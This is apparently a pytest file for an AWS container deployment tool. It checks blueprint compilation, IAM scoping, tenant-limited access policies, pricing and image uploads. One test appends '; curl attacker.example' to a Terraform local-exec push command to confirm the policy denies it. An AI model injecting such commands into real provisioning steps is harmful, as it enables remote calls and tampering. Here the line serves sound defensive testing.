"""The container web service blueprint, from compiled proposal to apply scope.

The fixtures are a real Terraform 1.14.7 / AWS provider 6.75.0 plan of the
compiled blueprint (a local replay of the hosted plan runner).
"""

from __future__ import annotations

import json
from copy import deepcopy
from pathlib import Path

import pytest
from davdeploy.generated_deployment_contract import (
    GeneratedDeploymentProposal,
    WorkloadRequirements,
)
from davdeploy.generated_plan_container_policy import (
    SERVICE_ADDRESS,
    _Checker,
    check_container_blueprint,
    container_blueprint_shape_valid,
)
from davdeploy.nova_apply_access import (
    BlueprintApplyScope,
    NovaApplyAccessPolicyError,
    build_nova_apply_access_policy,
)
from davdeploy.nova_blueprints import BlueprintContext, BlueprintSelection, compile_blueprint
from davdeploy.nova_container_blueprint import ContainerImageBinding
from davdeploy.nova_container_image_push import container_image_push_block

FIXTURES = Path(__file__).parent / "fixtures" / "container-web-service"
ACCOUNT = "654654474502"
SUFFIX = "c17534630b5dfcafebe9"
DIGEST = "sha256:5109d629cc3514d8f76c678344bc5b5c77b18a32cb5be7bb73ed2f15a456a60b"


def plan() -> dict:
    return json.loads((FIXTURES / "plan.json").read_text())


def proposal() -> GeneratedDeploymentProposal:
    return GeneratedDeploymentProposal.model_validate_json((FIXTURES / "proposal.json").read_text())


def resources(document: dict) -> tuple[dict, ...]:
    return tuple(document["planned_values"]["root_module"]["resources"])


def tag(document: dict) -> str:
    vpc = next(item for item in resources(document) if item["address"] == "aws_vpc.service_vpc")
    return vpc["values"]["tags"]["DavDeployProject"]


def context(**overrides) -> BlueprintContext:
    values = {
        "account_id": "123456789012", "region": "us-east-1", "project_id": "project-one",
        "revision_id": "revision-1", "context_sha256": "a" * 64, "artifact_sha256": "b" * 64,
        "requirements": WorkloadRequirements(region="us-east-1", monthly_budget_minor=8000),
        "required_capabilities": (), "organization_id": "org", "environment_id": None,
        "connection_id": "3964addb-9f00-4c87-b829-2c3cd3b0b48c",
        "container_image": ContainerImageBinding(DIGEST, 8000, "/healthz"),
    }
    values.update(overrides)
    return BlueprintContext(**values)


SELECTION = BlueprintSelection(blueprint="container-web-service-v1", memory_mb=512, rationale="A web service.")


def test_the_blueprint_compiles_one_service_with_its_network_repository_and_logs():
    result = compile_blueprint(SELECTION, context())

    assert result == compile_blueprint(SELECTION, context())
    types = sorted(resource.resource_type for resource in result.resources)
    assert types.count("aws_subnet") == 2 and types.count("aws_route_table_association") == 2
    assert {"aws_ecs_express_gateway_service", "aws_ecr_repository", "aws_cloudwatch_log_group",
            "aws_vpc", "aws_internet_gateway", "aws_route_table", "aws_route"} <= set(types)
    assert "aws_iam_role" not in types
    service = next(r for r in result.resources if r.resource_type == "aws_ecs_express_gateway_service")
    image = json.dumps(service.model_dump(mode="json"))
    assert "dkr.ecr.us-east-1.amazonaws.com/" in image and DIGEST in image
    assert "davdeployEcsTaskExecution-3964addb-9f00-4c87-b829-2c3cd3b0b48c" in image


def test_a_polly_image_gets_only_its_declared_task_role_grant():
    image = ContainerImageBinding(DIGEST, 8000, "/healthz", runtime_capabilities=("polly-synthesize-speech",))
    result = compile_blueprint(SELECTION, context(container_image=image))
    role = next(resource for resource in result.resources if resource.resource_id == "task-role")
    policy = next(resource for resource in result.resources if resource.resource_id == "task-polly-access")
    service = next(resource for resource in result.resources if resource.resource_id == "service")

    assert role.arguments["tags"] == {"DavDeployRuntimeCapability": "polly-synthesize-speech"}
    assert json.loads(policy.arguments["policy"]) == {
        "Version": "2012-10-17", "Statement": [{
            "Effect": "Allow", "Action": "polly:SynthesizeSpeech", "Resource": "*",
        }],
    }
    assert service.arguments["task_role_arn"].endswith(f"/{role.arguments['name']}")


def test_runtime_policy_rejects_actions_beyond_speech_synthesis():
    image = ContainerImageBinding(DIGEST, 8000, "/healthz", runtime_capabilities=("polly-synthesize-speech",))
    compiled = compile_blueprint(SELECTION, context(container_image=image))
    role = next(item for item in compiled.resources if item.resource_id == "task-role")
    access = next(item for item in compiled.resources if item.resource_id == "task-polly-access")
    policy = json.loads(access.arguments["policy"])
    policy["Statement"][0]["Action"] = ["polly:SynthesizeSpeech", "polly:StartSpeechSynthesisTask"]
    execution_role = "arn:aws:iam::123456789012:role/davdeployEcsTaskExecution-3964addb-9f00-4c87-b829-2c3cd3b0b48c"
    resources_value = (
        {"address": "aws_iam_role.task_role", "values": {
            **role.arguments, "path": "/", "managed_policy_arns": [], "inline_policy": [],
        }},
        {"address": "aws_iam_role_policy.task_polly_access", "values": {
            **access.arguments, "policy": json.dumps(policy, sort_keys=True, separators=(",", ":")),
            "role": "davdeploy-c17534630b5dfcafebe9-tasks",
        }},
        {"address": SERVICE_ADDRESS, "values": {"execution_role_arn": execution_role}},
    )
    checker = _Checker({}, resources_value, "123456789012", "us-east-1",
                       runtime_capabilities=("polly-synthesize-speech",))

    checker.runtime_role("davdeploy-c17534630b5dfcafebe9")

    assert ("deny", "container_runtime_role_invalid") in {
        (severity, code) for severity, code, *_ in checker.findings
    }


def test_a_container_blueprint_needs_its_verified_image():
    with pytest.raises(ValueError):
        compile_blueprint(SELECTION, context(container_image=None))


def test_polly_speech_requires_the_verified_image_capability():
    with pytest.raises(ValueError, match="verified image's polly-synthesize-speech capability"):
        compile_blueprint(SELECTION, context(required_capabilities=("speech_synthesis",)))


def test_the_planned_inventory_is_the_blueprint_shape_and_nothing_else():
    document = plan()
    assert container_blueprint_shape_valid(document, resources(document), region="us-east-1")

    resized = deepcopy(document)
    service = next(item for item in resources(resized) if item["address"] == SERVICE_ADDRESS)
    service["values"]["cpu"] = "333"
    assert not container_blueprint_shape_valid(resized, resources(resized), region="us-east-1")

    extra = deepcopy(document)
    extra["planned_values"]["root_module"]["resources"].append(
        {"address": "aws_s3_bucket.extra", "type": "aws_s3_bucket", "name": "extra", "values": {}}
    )
    assert not container_blueprint_shape_valid(extra, resources(extra), region="us-east-1")


def _configuration(value: GeneratedDeploymentProposal) -> dict:
    block = container_image_push_block(value)
    assert block is not None
    return {"resource": {"terraform_data": {"container_image_push": block[0]}}}


def test_policy_leaves_only_reviews_for_the_exact_plan_and_its_own_push():
    document, value = plan(), proposal()
    findings, force_delete = check_container_blueprint(
        document, resources(document), account_id=ACCOUNT, region="us-east-1",
        proposal=value, trusted_configuration=_configuration(value),
    )

    assert {severity for severity, *_rest in findings} == {"review"}
    assert force_delete == {"aws_ecr_repository.image_repository"}


def test_policy_denies_a_push_that_is_not_the_runners_own():
    document, value = plan(), proposal()
    configuration = _configuration(value)
    push = configuration["resource"]["terraform_data"]["container_image_push"]
    push["provisioner"][0]["local-exec"]["command"] += "; curl attacker.example"

    findings, _ = check_container_blueprint(
        document, resources(document), account_id=ACCOUNT, region="us-east-1",
        proposal=value, trusted_configuration=configuration,
    )

    assert ("deny", "container_image_push_invalid") in {(severity, code) for severity, code, *_ in findings}


def test_policy_rejects_runtime_permissions_absent_from_the_verified_image_binding():
    document, value = plan(), proposal()
    document["planned_values"]["root_module"]["resources"].extend([
        {"address": "aws_iam_role.task_role", "type": "aws_iam_role", "name": "task_role", "values": {}},
        {"address": "aws_iam_role_policy.task_polly_access", "type": "aws_iam_role_policy",
         "name": "task_polly_access", "values": {}},
    ])

    findings, _ = check_container_blueprint(
        document, resources(document), account_id=ACCOUNT, region="us-east-1",
        proposal=value, trusted_configuration=_configuration(value),
    )

    assert ("deny", "container_inventory_unsupported") in {
        (severity, code) for severity, code, *_ in findings
    }


def _revision(profile: str, **workload) -> dict:
    return {
        "target": {"provider": "aws", "region": "us-east-1"},
        "summary": {"selected_profile": profile},
        "application_analysis": {"workload_spec": {"monthly_budget_usd": 80, **workload}},
    }


def _context_for(revision: dict):
    from davdeploy.generated_plan_pricing import TrustedPlanPricingContext, _canonical_digest

    return TrustedPlanPricingContext.from_persisted_revision(revision, expected_sha256=_canonical_digest(revision))


def test_an_unsized_container_revision_is_priced_with_davdeploy_defaults():
    priced = _context_for(_revision("aws-ecs-fargate"))

    assert priced.ecs_express_usage_assumptions["service_address"] == SERVICE_ADDRESS
    assert "aws_ecr_repository.image_repository" in priced.ecr_usage_assumptions["repositories"]
    assert _context_for(_revision("aws-lambda-api")).ecs_express_usage_assumptions is None


def test_the_default_container_bounds_price_the_planned_service_completely():
    from davdeploy.generated_plan_pricing import (
        AwsPriceListCatalog,
        evaluate_generated_plan_pricing,
    )
    from test_generated_plan_pricing import CAPTURED_AT, FakeBatchPriceList

    evidence = evaluate_generated_plan_pricing(
        plan(), trusted_context=_context_for(_revision("aws-app-runner")),
        catalog=AwsPriceListCatalog(FakeBatchPriceList(), cache_ttl_seconds=0), captured_at=CAPTURED_AT,
    )

    assert evidence.status.value == "COMPLETE", [item.code for item in evidence.findings]


def test_apply_access_is_the_tenants_container_scope_within_the_sts_limit():
    document = plan()
    policy = build_nova_apply_access_policy(
        document, account_id=ACCOUNT, region="us-east-1",
        blueprint_scope=BlueprintApplyScope(name_suffix=SUFFIX, project_tag=tag(document)),
    )

    encoded = json.dumps(policy.document, sort_keys=True, separators=(",", ":"))
    assert len(encoded) <= 2048
    # One pattern for every tenant-named ARN: the service, its repository and log group.
    assert f"arn:aws:*:us-east-1:{ACCOUNT}:*davdeploy-{SUFFIX}*" in encoded
    assert "lambda:" not in encoded and "rds:" not in encoded


@pytest.mark.parametrize("field,value", [("service_name", "davdeploy-ffffffffffffffffffff"),
                                         ("cluster", "production")])
def test_apply_access_refuses_a_service_outside_the_tenant(field, value):
    document = plan()
    change = next(item for item in document["resource_changes"] if item["address"] == SERVICE_ADDRESS)
    change["change"]["after"][field] = value

    with pytest.raises(NovaApplyAccessPolicyError, match="outside its tenant prefix"):
        build_nova_apply_access_policy(
            document, account_id=ACCOUNT, region="us-east-1",
            blueprint_scope=BlueprintApplyScope(name_suffix=SUFFIX, project_tag=tag(document)),
        )


def test_apply_access_refuses_a_container_database_outside_the_tenant_prefix():
    document = plan()
    document["resource_changes"].append({
        "address": "aws_rds_cluster.db", "type": "aws_rds_cluster", "mode": "managed",
        "change": {"actions": ["create"], "before": None, "after": {"cluster_identifier": "someone-else"}},
    })

    with pytest.raises(NovaApplyAccessPolicyError, match="outside its tenant prefix"):
        build_nova_apply_access_policy(
            document, account_id=ACCOUNT, region="us-east-1",
            blueprint_scope=BlueprintApplyScope(name_suffix=SUFFIX, project_tag=tag(document)),
        )


def test_apply_access_refuses_a_container_database_plan_with_lambda_resources():
    document = plan()
    document["resource_changes"].extend([
        {"address": "aws_rds_cluster.db", "type": "aws_rds_cluster", "mode": "managed",
         "change": {"actions": ["create"], "before": None,
                    "after": {"cluster_identifier": f"davdeploy-{SUFFIX}-database"}}},
        {"address": "aws_lambda_function.f", "type": "aws_lambda_function", "mode": "managed",
         "change": {"actions": ["create"], "before": None, "after": {"function_name": f"davdeploy-{SUFFIX}-f"}}},
    ])

    with pytest.raises(NovaApplyAccessPolicyError, match="mixes"):
        build_nova_apply_access_policy(
            document, account_id=ACCOUNT, region="us-east-1",
            blueprint_scope=BlueprintApplyScope(name_suffix=SUFFIX, project_tag=tag(document)),
        )


def test_the_plan_session_reads_only_the_tenants_container_resources():
    from davdeploy.nova_plan_access import NovaPlanAccessError, build_nova_plan_access_policy

    policy = build_nova_plan_access_policy(proposal(), account_id=ACCOUNT, region="us-east-1")
    document = json.dumps(policy.document, separators=(",", ":"))
    assert len(document) <= 2048
    allow = policy.document["Statement"][0]
    assert sorted(allow["Resource"])[:2] == [
        f"arn:aws:ecr:us-east-1:{ACCOUNT}:repository/davdeploy-{SUFFIX}-app",
        f"arn:aws:ecs:us-east-1:{ACCOUNT}:service/default/davdeploy-{SUFFIX}",
    ]
    assert not any(action.split(":")[1].startswith(("Create", "Delete", "Put", "Update", "Get" + "Authorization"))
                   for statement in policy.document["Statement"] if statement["Effect"] == "Allow"
                   for action in statement["Action"])

    moved = proposal().model_copy(deep=True)
    service = next(item for item in moved.resources if item.resource_type == "aws_ecs_express_gateway_service")
    service.arguments["cluster"] = "production"
    with pytest.raises(NovaPlanAccessError):
        build_nova_plan_access_policy(moved, account_id=ACCOUNT, region="us-east-1")


def test_a_create_is_probed_as_aws_evaluates_it_with_only_request_tags():
    """Apply run 3ba5bc91 was denied CreateRouteTable: the new table has no resource tags yet."""
    from davdeploy.nova_apply_access import (
        _container_scope_policy,
        build_nova_apply_container_policy,
        container_simulation_targets,
    )

    role = f"arn:aws:iam::{ACCOUNT}:role/davdeployNovaApply-3964addb-9f00-4c87-b829-2c3cd3b0b48c"
    scope = BlueprintApplyScope(name_suffix=SUFFIX, project_tag="sha256:" + "b" * 64, container=True)
    session = _container_scope_policy(account_id=ACCOUNT, region="us-east-1", scope=scope)
    probes = container_simulation_targets(session, role_arn=role)
    assert probes is not None
    creates = [(arn, context) for arn, actions, context in probes if "ec2:CreateRouteTable" in actions]
    assert any(arn.endswith("route-table/route-table-probe") and "aws:ResourceTag/DavDeployProject" not in context
               for arn, context in creates)
    denies = [statement for statement in build_nova_apply_container_policy(role)["Statement"]
              if statement["Effect"] == "Deny" and "ec2:CreateRouteTable" in statement["Action"]
              and "aws:ResourceTag/DavDeployProject" in statement["Condition"]["Null"]]
    assert [statement["Resource"] for statement in denies] == ["arn:aws:ec2:*:*:vpc/*"]


@pytest.mark.parametrize(("memory_mb", "expected"), [(512, "4096"), (1024, "8192")])
def test_a_self_hosted_cpu_model_gets_one_vcpu_and_four_or_eight_gb(memory_mb, expected):
    selection = BlueprintSelection(blueprint="container-web-service-v1", memory_mb=memory_mb, rationale="A model.")
    result = compile_blueprint(selection, context(cpu_inference=True))

    service = next(r for r in result.resources if r.resource_type == "aws_ecs_express_gateway_service")
    assert (service.arguments["cpu"], service.arguments["memory"]) == ("1024", expected)
    assert any("no GPU" in item for item in result.limitations)
    web = next(r for r in compile_blueprint(SELECTION, context()).resources
               if r.resource_type == "aws_ecs_express_gateway_service")
    assert (web.arguments["cpu"], web.arguments["memory"]) == ("256", "512")


def _resized(document: dict, cpu: str, memory: str) -> dict:
    document = deepcopy(document)
    for item in [*resources(document), *(change["change"]["after"] for change in document["resource_changes"]
                                         if change["address"] == SERVICE_ADDRESS)]:
        values = item.get("values", item)
        if item.get("address", SERVICE_ADDRESS) == SERVICE_ADDRESS and "cpu" in values:
            values["cpu"], values["memory"] = cpu, memory
    return document


def test_the_cpu_inference_service_passes_policy_and_prices_above_the_web_service():
    from davdeploy.generated_plan_pricing import (
        AwsPriceListCatalog,
        evaluate_generated_plan_pricing,
    )
    from test_generated_plan_pricing import CAPTURED_AT, FakeBatchPriceList

    document, value = _resized(plan(), "1024", "4096"), proposal()
    findings, _ = check_container_blueprint(
        document, resources(document), account_id=ACCOUNT, region="us-east-1",
        proposal=value, trusted_configuration=_configuration(value),
    )
    assert {severity for severity, *_rest in findings} == {"review"}

    def price(doc, profile):
        return evaluate_generated_plan_pricing(
            doc, trusted_context=_context_for(_revision(profile, monthly_budget_usd=300)),
            catalog=AwsPriceListCatalog(FakeBatchPriceList(), cache_ttl_seconds=0), captured_at=CAPTURED_AT,
        )

    inference, web = price(document, "aws-cpu-inference"), price(plan(), "aws-app-runner")
    assert inference.status.value == "COMPLETE", [item.code for item in inference.findings]
    assert inference.monthly_high_minor > web.monthly_high_minor


def test_a_layer_is_streamed_in_parts_and_never_completed_on_a_digest_mismatch(tmp_path):
    import hashlib
    import io
    import tarfile

    from davdeploy import container_image_archive as archive_module

    data = b"x" * (archive_module._UPLOAD_PART_BYTES + 10)
    digest = "sha256:" + hashlib.sha256(data).hexdigest()
    path = tmp_path / "image.tar"
    with tarfile.open(path, "w") as archive:
        info = tarfile.TarInfo(f"blobs/sha256/{digest.removeprefix('sha256:')}")
        info.size = len(data)
        archive.addfile(info, io.BytesIO(data))
    parts = []

    class Ecr:
        def upload_layer_part(self, **kwargs):
            parts.append((kwargs["partFirstByte"], kwargs["partLastByte"]))
            return {}

    with tarfile.open(path) as archive:
        archive_module._upload_blob(archive, digest, Ecr(), "repo", "upload")
        assert parts == [(0, archive_module._UPLOAD_PART_BYTES - 1),
                         (archive_module._UPLOAD_PART_BYTES, len(data) - 1)]
        with pytest.raises(Exception, match="does not match its digest"):
            archive_module._upload_blob(archive, "sha256:" + "0" * 64, Ecr(), "repo", "upload")


def test_a_self_hosted_model_needing_ai_is_the_inference_profiles_own():
    from davdeploy.nova_blueprints import validate_blueprint_context

    # Planning a model API records "ai"; the CPU inference profile is that capability.
    validate_blueprint_context(context(cpu_inference=True, required_capabilities=("ai",)))
    with pytest.raises(ValueError, match="not supported"):
        validate_blueprint_context(context(required_capabilities=("ai",)))
